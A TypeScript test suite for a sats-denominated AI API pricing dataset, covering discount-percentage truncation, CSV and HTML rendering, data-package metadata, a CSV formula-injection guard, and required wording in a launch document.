    if (r.s4tCacheWrite5mUsdPer1M !== null) assert.equal(r.s4tCacheWrite5mSatsPer1M, satsCeilExact(r.s4tCacheWrite5mUsdPer1M, btcUsd));
    if (r.s4tOutputUsdPer1M !== null) assert.equal(r.s4tOutputSatsPer1M, satsCeilExact(r.s4tOutputUsdPer1M, btcUsd));
    if (r.s4tPerCallUsd !== null) assert.equal(r.s4tPerCallSats, satsCeilExact(r.s4tPerCallUsd, btcUsd));
    if (r.example1mIn200kOutUsd !== null) assert.equal(r.example1mIn200kOutSats, satsCeilExact(r.example1mIn200kOutUsd, btcUsd));
  }
});

test('P1-A5 & Astra W3-40 P1-B: discountVsListPct preserves signed markups and uses toward-zero truncation on tiny markups', () => {
  const catalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'gpt-6.1-sol',
      inputUnitsPer1M: 0.5,
      outputUnitsPer1M: 2,
      listUsd: [0.5, 1],
    }),
    makeSyntheticModel({
      model: 'claude-sonnet-5-5',
      inputUnitsPer1M: 1.25,
      outputUnitsPer1M: 1.25,
      listUsd: [1, 1],
    }),
    makeSyntheticModel({
      model: 'at-list-model',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 1,
      listUsd: [1, 1],
    }),
    // Exact Astra W3-40 P1-B PoC: outUsd = 1.000001 vs offOut = 1.0 (-0.0001%)
    makeSyntheticModel({
      model: 'tiny-markup-model',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 1.000001,
      listUsd: [1, 1],
    }),
    // -1.5% markup truncates toward zero to -1 (+1% above list), not -2 (+2%)
    makeSyntheticModel({
      model: 'one-half-markup-model',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 1.015,
      listUsd: [1, 1],
    }),
  ]);
  const ds = buildPricingDatasetFromCatalog(catalog);

  assert.equal(ds.rows[0].discountVsListPct, -100, '2x list must report -100%, not 0%');
  assert.equal(ds.rows[1].discountVsListPct, -25, '1.25x list must report -25%, not 0%');
  assert.equal(ds.rows[2].discountVsListPct, 0, 'exact list must report 0%');
  assert.ok(Object.is(ds.rows[3].discountVsListPct, 0), 'tiny negative markup 1.000001 vs 1.0 must truncate toward zero to +0, not -1 or -0');
  assert.equal(ds.rows[4].discountVsListPct, -1, '-1.5% markup must truncate toward zero to -1, not floor to -2');

  const csvLines = renderPricingCsv(ds).trimEnd().split('\n');
  const headers = parseCsvRow(csvLines[0]);
  const discIdx = headers.indexOf('discount_vs_list_pct');
  assert.equal(parseCsvRow(csvLines[1])[discIdx], '-100');
  assert.equal(parseCsvRow(csvLines[2])[discIdx], '-25');
  assert.equal(parseCsvRow(csvLines[3])[discIdx], '0');
  assert.equal(parseCsvRow(csvLines[4])[discIdx], '0');
  assert.equal(parseCsvRow(csvLines[5])[discIdx], '-1');

  const html = renderPricingPageHtml(ds);
  assert.ok(html.includes('+100% vs list;'));
  assert.ok(html.includes('+100% above list'));
  assert.ok(html.includes('+25% vs list;'));
  assert.ok(html.includes('+25% above list'));
  assert.ok(html.includes('0% vs list;'));
  assert.equal(html.includes('+1% above list'), false, 'tiny markup must not display +1% above list in worked table');
  assert.equal(html.includes('--100%'), false, 'must never emit double-negative --100%');
  assert.equal(html.includes('-0% vs list'), false, 'must never emit -0%');
});

test('Grok W3-19: docs/launch-pack-2027-q1.md closes BOLT11 wording, citations, provider cache windows, competitors, sequencing, and hype scrubs', () => {
  const docPath = path.resolve(import.meta.dirname, '..', 'docs', 'launch-pack-2027-q1.md');
  const text = fs.readFileSync(docPath, 'utf8');

  // Scrubbed errors & hype
  assert.equal(/mints a lazy BOLT11|mint lazy BOLT11/i.test(text), false, 'stale BOLT11 minting phrasing must be removed');
  assert.equal(text.includes('~210 points'), false, 'stale HN score must be removed');
  assert.equal(text.includes('actually cleared'), false, 'hype phrase "actually cleared" must be removed');
  assert.equal(text.includes('Zero Hype'), false, 'hype phrase "Zero Hype" must be removed');
  assert.equal(text.includes('Sats4Tokens Global Launch'), false, 'hype word "Global" must be removed from title');
  assert.equal(text.includes('49/51 matched'), false, 'catalog model count must not be embedded in sample output');

  // Outside the §0 kill-list, zero-KYC and trustless must not appear in copyable cells
  const afterKillList = text.slice(text.indexOf('## 1.'));
  assert.equal(/zero-kyc/i.test(afterKillList), false, 'zero-KYC must not appear outside §0 kill-list');
  assert.equal(/\btrustless\b/i.test(afterKillList), false, 'trustless must not appear outside §0 kill-list');

  // Required technical corrections & Grok W3-19 additions
  assert.ok(text.includes('requests a BOLT11 invoice from the configured mint; POST /api/order/:id/token submits a pasted Cashu token for a swap'));
  assert.ok(text.includes('arXiv:2604.08407'));
  assert.ok(text.includes('9 injecting code, 17 touching AWS canaries, 1 draining ETH'));
  assert.ok(text.includes('arXiv:2608.17485'));
  assert.ok(text.includes('30-minute write 1.25x') || text.includes('30m 1.25x'));
  assert.ok(text.includes('12-hour write 2.5x') || text.includes('12h 2.5x'));
  assert.ok(text.includes('2027-01-11'));
  for (const competitor of ['Routstr', 'Lampo', 'NanoGPT', 'Metaplex x402', 'OpenCheap']) {
    assert.ok(text.includes(competitor), `missing competitor comparison for ${competitor}`);
  }
  assert.ok(text.includes('No directory or awesome-list PR blasts in launch week'));
  assert.ok(text.includes('at least 3 days'));
  assert.ok(text.includes('/pricing') && text.includes('/calculator'));
  assert.equal(CJK_RE.test(text), false);
  assert.equal(LEAK_RE.test(text), false);
});

test('Canonical CSV CWE-1236 property invariant: zero unguarded formula prefixes across all 51 rows', () => {
  const csv = renderPricingCsv(buildPricingDataset());
  const lines = csv.trimEnd().split('\n');
  assert.equal(lines.length, 52);
  const FORMULA_START = /^[\s\uFEFF\u200B]*[=+\-@|\t\r\u2212]/;
  const NEG_NUM = /^-\d+(?:\.\d+)?$/;
  for (let i = 1; i < lines.length; i++) {
    const cols = parseCsvRow(lines[i]);
    for (const cell of cols) {
      if (NEG_NUM.test(cell)) continue;
      assert.equal(FORMULA_START.test(cell), false, `CSV row ${i} has unguarded formula-like cell: ${JSON.stringify(cell)}`);
    }
  }
});

test('Astra W3-40 P1-A edge cases: Sonnet with null cacheRead falls back to cached peer, and pure-image catalogs do not crash', () => {
  const sonnetNoCacheCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'claude-sonnet-5-5',
      label: 'Sonnet No Cache',
      vendor: 'Anthropic',
      inputUnitsPer1M: 2,
      outputUnitsPer1M: 10,
      cacheReadUnitsPer1M: null,
      cacheReadEur: null,
      listUsd: [2, 10],
    }),
    makeSyntheticModel({
      model: 'gpt-6.1-sol',
      label: 'GPT 6.1 Sol',
      vendor: 'OpenAI',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 4,
      cacheReadUnitsPer1M: 0.1,
      listUsd: [2, 10],
    }),
  ]);
  const ds = buildPricingDatasetFromCatalog(sonnetNoCacheCatalog);
  const workedHtml = renderWorkedExampleRows(ds);
  assert.equal(workedHtml.includes('<code>claude-sonnet-5-5</code> (80% cached)'), false);
  assert.ok(workedHtml.includes('<code>gpt-6.1-sol</code> (80% cached)'));

  const imageOnlyCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'img-only',
      category: 'image',
      inputUnitsPer1M: null,
      outputUnitsPer1M: null,
      cacheReadUnitsPer1M: null,
      cacheWrite5mUnitsPer1M: null,
      perCallUnits: 0.05,
      listUsd: null,
    }),
  ]);
  const imgDs = buildPricingDatasetFromCatalog(imageOnlyCatalog);
  const imgWorkedHtml = renderWorkedExampleRows(imgDs);
  assert.ok(imgWorkedHtml.includes('<tbody></tbody>'));
});

test('Astra W3-40 P1-B HTML worked-table rendering: tiny 1.000001 markup renders At official list (0%), -1.5% renders +1% above list', () => {
  const tinyCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'tiny-markup-only',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 1.000001,
      listUsd: [1, 1],
    }),
  ]);
  const tinyDs = buildPricingDatasetFromCatalog(tinyCatalog);
  const tinyWorked = renderWorkedExampleRows(tinyDs);
  assert.ok(tinyWorked.includes('At official list (0%)'));
  assert.equal(tinyWorked.includes('+1% above list'), false);

  const halfCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'half-markup-only',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 1.015,
      listUsd: [1, 1],
    }),
  ]);
  const halfDs = buildPricingDatasetFromCatalog(halfCatalog);
  const halfWorked = renderWorkedExampleRows(halfDs);
  assert.ok(halfWorked.includes('+1% above list'));
  assert.equal(halfWorked.includes('+2% above list'), false);

  const tinyDiscountCatalog = makeSyntheticCatalog([
    makeSyntheticModel({
      model: 'tiny-discount-only',
      inputUnitsPer1M: 1,
      outputUnitsPer1M: 0.999999,
      listUsd: [1, 1],
    }),
  ]);
  const tinyDiscDs = buildPricingDatasetFromCatalog(tinyDiscountCatalog);
  assert.ok(Object.is(tinyDiscDs.rows[0].discountVsListPct, 0));
});

test('Frictionless buildFrictionlessDataPackage matches CSV schema 1:1 and tracks synthetic byte/SHA-256/row_count', () => {
  const canonicalDp = buildFrictionlessDataPackage();
  const csvHeader = parseCsvRow(renderPricingCsv().trimEnd().split('\n')[0]);
  const csvResource = canonicalDp.resources.find((r) => r.path === '/pricing.csv')!;
  assert.equal(csvResource.schema?.fields.length, csvHeader.length);
  assert.deepEqual(
    csvResource.schema?.fields.map((f) => f.name),
    PRICING_CSV_FIELDS.map((f) => f.name),
  );
  assert.deepEqual(
    csvResource.schema?.fields.map((f) => f.name),
    csvHeader,
  );
  assert.equal(canonicalDp.title.includes('51'), false, 'datapackage title must avoid model-count headline');

  const synthDs = buildPricingDatasetFromCatalog(
    makeSyntheticCatalog([
      makeSyntheticModel({ model: 'm-a' }),
      makeSyntheticModel({ model: 'm-b' }),
    ]),
  );
  const synthDp = buildFrictionlessDataPackage(synthDs);
  const synthJson = renderPricingJson(synthDs);
  const synthCsv = renderPricingCsv(synthDs);
  const jsonRes = synthDp.resources.find((r) => r.path === '/pricing.json')!;
  const csvRes = synthDp.resources.find((r) => r.path === '/pricing.csv')!;
  assert.equal(jsonRes.row_count, 2);
  assert.equal(csvRes.row_count, 2);
  assert.equal(jsonRes.bytes, Buffer.byteLength(synthJson, 'utf8'));
  assert.equal(csvRes.bytes, Buffer.byteLength(synthCsv, 'utf8'));
  assert.equal(jsonRes.sha256, crypto.createHash('sha256').update(synthJson, 'utf8').digest('hex'));
  assert.equal(csvRes.sha256, crypto.createHash('sha256').update(synthCsv, 'utf8').digest('hex'));
  assert.equal(renderDataPackageJson(synthDs), JSON.stringify(synthDp, null, 2) + '\n');
});

test('Zero-JS fallback fragment and /pricing <head> expose /datapackage.json with zero model-count headlines', () => {
  const ds = buildPricingDataset();
  const frag = renderPricingFallbackFragment(ds);
  assert.match(frag, /<h1>Sats4Tokens AI API Pricing in USD &amp; Satoshis<\/h1>/);
  assert.ok(frag.includes('/datapackage.json'));
  assert.equal(frag.includes('(51 Models)'), false);

  const page = renderPricingPageHtml(ds);
  assert.ok(page.includes('<link rel="alternate" type="application/json" href="/datapackage.json">'));
  assert.ok(page.includes('href="/datapackage.json"'));
});
